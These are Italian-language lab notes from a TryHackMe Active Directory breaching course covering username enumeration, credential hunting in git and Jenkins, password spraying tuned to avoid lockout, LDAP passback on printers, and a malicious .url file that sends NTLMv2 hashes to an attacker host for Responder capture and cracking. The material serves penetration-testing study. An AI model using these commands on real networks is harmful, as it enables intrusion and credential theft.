# AD Breaching — Ottenere le prime credenziali

> Da THM "Intro to AD Breaching". Fase iniziale della kill chain AD: da zero credenziali al primo account valido.

## OSINT — costruire la lista username

Fonti: LinkedIn (`linkedin2username`), GitHub/GitLab (email nei commit), data breach, sito aziendale, annunci di lavoro.

Formati comuni: `nome.cognome` · `nomecognome` · `ncognome` · `nome.c` · `nome` · `cognome.nome`

## Validazione username + DNS enum

```bash
# Valida username via Kerberos (NO lockout: la pre-auth fallita non conta)
kerbrute userenum -d thm.loc --dc DC_IP usernames.txt -o valid_users.txt

# Pulisci l'output per avere solo username
grep "VALID USERNAME" valid_users.txt | awk '{print $NF}' | sed 's/@thm.loc//' > clean_users.txt

# Record SRV: trova DC, KDC, mail server
nslookup -type=SRV _ldap._tcp.dc._msdcs.thm.loc DC_IP
nslookup -type=SRV _kerberos._tcp.thm.loc DC_IP
nslookup -type=MX thm.loc DC_IP
```
⚠️ Genera Event ID 4768 sul DC (non è silenzioso, ma non locka account).

## Credential Discovery (T1552 — Unsecured Credentials)

```bash
# Cerca credenziali nella history dei commit Git (restano anche se "rimosse")
git log -p | grep -i "password\|secret\|token\|key\|credential"

# Scan automatico di un repo (pattern noti + alta entropia)
trufflehog git file:///path/to/repo

# Log di build Jenkins via API (spesso credenziali in chiaro)
curl http://ci.thm.loc/job/JOB_NAME/lastBuild/consoleText | grep -i "password\|secret\|token\|credential"
```
Cercare anche: `.env`, `web.config`, `appsettings.json`, `Jenkinsfile`, `.gitlab-ci.yml`, wiki interne, `unattend.xml` su share SMB, default cred Jenkins `admin:admin`.

## Password Spraying con NetExec

```bash
# Leggi la password policy (serve una credenziale valida)
nxc smb DC_IP -u 'utente' -p 'password' --pass-pol

# Spraying: UNA password su tutti gli utenti, continua dopo i successi
nxc smb DC_IP -u clean_users.txt -p 'MegaCorp01!' --continue-on-success

# Con jitter random per ridurre lockout/detection
nxc smb DC_IP -u clean_users.txt -p 'MegaCorp01!' --continue-on-success --jitter 2-5
```
**Output:** `[+]`=valido · `STATUS_LOGON_FAILURE`=password errata · `STATUS_ACCOUNT_DISABLED`=disabilitato (non conta per lockout) · `STATUS_ACCOUNT_LOCKED_OUT`=**STOP, stai lockando** · `(Pwn3d!)`=admin locale.
**Regole:** max (threshold-1) password per finestra di osservazione · pattern tipici: `Stagione2025!`, `NomeAzienda01!`, password default onboarding.
Altri target di spray: OWA, RDP, VPN, LDAP (basta cambiare protocollo in nxc).

## Coercion — LDAP Passback (stampanti/MFP)

Dispositivi (stampanti, scanner) salvano credenziali LDAP di un service account. Si cambia il server LDAP verso la nostra macchina e si preme "Test Connection":

```bash
# Listener per catturare il bind LDAP in chiaro
nc -lvnp 3489
```
1. Accedi al pannello web della stampante (default: `admin:admin`, Ricoh `admin:` vuoto, Canon `ADMIN:canon`)
2. Pagina config LDAP → sostituisci IP server con il tuo (tun0) + porta 3489 → Save
3. Clicca "Test Connection" → le credenziali arrivano in chiaro su nc
⚠️ Se il device negozia SASL/TLS serve un rogue LDAP server (`slapd` o `ldapd.py` di Impacket).

```bash
# Verifica le credenziali catturate
nxc smb DC_IP -u 'svc.ldap' -p 'PASSWORD_CATTURATA'
```

## Coercion — File .url su share scrivibile (T1187 Forced Authentication)

Windows Explorer renderizza l'icona appena apre la cartella → UNC path nel file `.url` → invio automatico hash NTLMv2. (`.scf`/`desktop.ini` sono patchati, `.url` funziona ancora.)

```bash
# Crea lo shortcut malevolo (virgolette su 'FINE' fondamentali per i backslash!)
cat > @Shortcut.url << 'FINE'
[InternetShortcut]
URL=http://thm.loc
WorkingDirectory=thm
IconFile=\\TUO_IP_TUN0\icons\icon.ico
IconIndex=1
FINE
```
La `@` iniziale lo mette in cima alla lista → renderizzato per primo.

```bash
# Listener che cattura gli hash NTLMv2
sudo responder -I tun0

# Upload del file sulla share scrivibile
smbclient //SERVER1.thm.loc/shared-docs -U 'THM\alice.moore%MegaCorp01!'
# nella shell smb: put @Shortcut.url

# Crack dell'hash NetNTLMv2 catturato (NON è usabile per pass-the-hash)
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

## Coercion avanzate (cenni)
PetitPotam · PrinterBug/SpoolSample · DFSCoerce → forzano anche i DC ad autenticarsi; combinate con NTLM relay.

## Mitigazioni (sintesi)
Vault per i segreti · no credenziali nei repo · lockout policy + monitor 4625 · LDAPS · cambio credenziali default device · SMB signing.
